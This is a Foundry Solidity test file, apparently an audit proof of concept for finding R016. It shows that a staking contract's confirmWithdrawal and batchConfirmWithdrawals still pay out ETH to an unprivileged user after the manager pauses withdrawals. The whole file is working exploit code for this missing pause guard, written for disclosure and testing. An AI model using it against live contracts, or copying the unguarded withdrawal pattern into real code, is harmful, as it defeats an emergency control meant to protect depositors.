// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../Base.t.sol";

/**
 * PoC for R016 — StakingManager.confirmWithdrawal / batchConfirmWithdrawals lack
 * the `whenWithdrawalNotPaused` guard that `queueWithdrawal` carries.
 *
 * Funding model (no fabricated preconditions):
 *   The contract's ETH comes from the buffer. `stake()` with `targetBuffer >= amount`
 *   leaves the whole deposit inside StakingManager as `hypeBuffer`, so the contract
 *   really holds ETH that was paid in by a normal user. No `vm.deal` on any protocol
 *   contract, no L1Write mock, no state rewriting.
 *
 * Attacker identity: `attacker` is a plain user with no role.
 *   Its own capital is funded with `vm.deal(attacker, 1 ether)` — an ordinary user's
 *   stake, explicitly noted as attacker principal.
 *
 * Privileged calls, all of them legitimate operations, all outside the exploit body:
 *   - MANAGER_ROLE: activateValidator, setDelegation, setTargetBuffer, pauseWithdrawal
 *   The pause is the operator doing its job — it is the condition under test, not part
 *   of the exploit.
 */
contract PoC_R016_Test is BaseTest {
    address public attacker = makeAddr("attacker");
    address public validator = makeAddr("validator");

    uint256 internal constant STAKE_AMOUNT = 1 ether;

    function setUp() public override {
        super.setUp();

        vm.startPrank(manager);
        validatorManager.activateValidator(validator);
        validatorManager.setDelegation(address(stakingManager), validator);
        // Buffer large enough to hold the whole stake inside the contract.
        stakingManager.setTargetBuffer(10 ether);
        vm.stopPrank();

        // Attacker principal: an ordinary user's stake money.
        vm.deal(attacker, STAKE_AMOUNT);
    }

    /// @dev common setup: stake, queue, pause, warp past the 7-day delay
    function _stageAndPause() internal {
        vm.prank(attacker);
        stakingManager.stake{value: STAKE_AMOUNT}();

        vm.startPrank(attacker);
        kHYPE.approve(address(stakingManager), STAKE_AMOUNT);
        stakingManager.queueWithdrawal(STAKE_AMOUNT);
        vm.stopPrank();

        vm.prank(manager);
        stakingManager.pauseWithdrawal();

        vm.warp(block.timestamp + 7 days + 1);
    }

    /// Precondition check: staking into the buffer really does fund the contract.
    function test_fundingPath_reallyFundsContract() public {
        uint256 balBefore = address(stakingManager).balance;
        uint256 bufBefore = stakingManager.hypeBuffer();

        vm.prank(attacker);
        stakingManager.stake{value: STAKE_AMOUNT}();

        assertEq(address(stakingManager).balance, balBefore + STAKE_AMOUNT, "contract ETH did not increase");
        assertGt(stakingManager.hypeBuffer(), bufBefore, "hypeBuffer did not increase");
        assertEq(stakingManager.hypeBuffer(), STAKE_AMOUNT, "whole stake should sit in the buffer");
    }

    /// Single-path: confirmWithdrawal still pays while withdrawals are paused.
    function test_vulnerability_confirmWithdrawal_paysWhilePaused() public {
        _stageAndPause();

        assertTrue(stakingManager.withdrawalPaused(), "withdrawals should be paused");

        // Control: new requests are refused, so the pause is not a no-op.
        vm.startPrank(attacker);
        kHYPE.approve(address(stakingManager), 0);
        vm.expectRevert("Withdrawals are paused");
        stakingManager.queueWithdrawal(1);
        vm.stopPrank();

        uint256 balBefore = attacker.balance;

        vm.prank(attacker);
        stakingManager.confirmWithdrawal(0);

        uint256 received = attacker.balance - balBefore;
        assertGt(received, 0, "confirmWithdrawal paid out while withdrawals were paused");
    }

    /// Batch-path: batchConfirmWithdrawals still pays while withdrawals are paused.
    function test_vulnerability_batchConfirmWithdrawals_paysWhilePaused() public {
        _stageAndPause();

        assertTrue(stakingManager.withdrawalPaused(), "withdrawals should be paused");

        uint256[] memory ids = new uint256[](1);
        ids[0] = 0;

        uint256 balBefore = attacker.balance;

        vm.prank(attacker);
        stakingManager.batchConfirmWithdrawals(ids);

        uint256 received = attacker.balance - balBefore;
        assertGt(received, 0, "batchConfirmWithdrawals paid out while withdrawals were paused");
    }
}
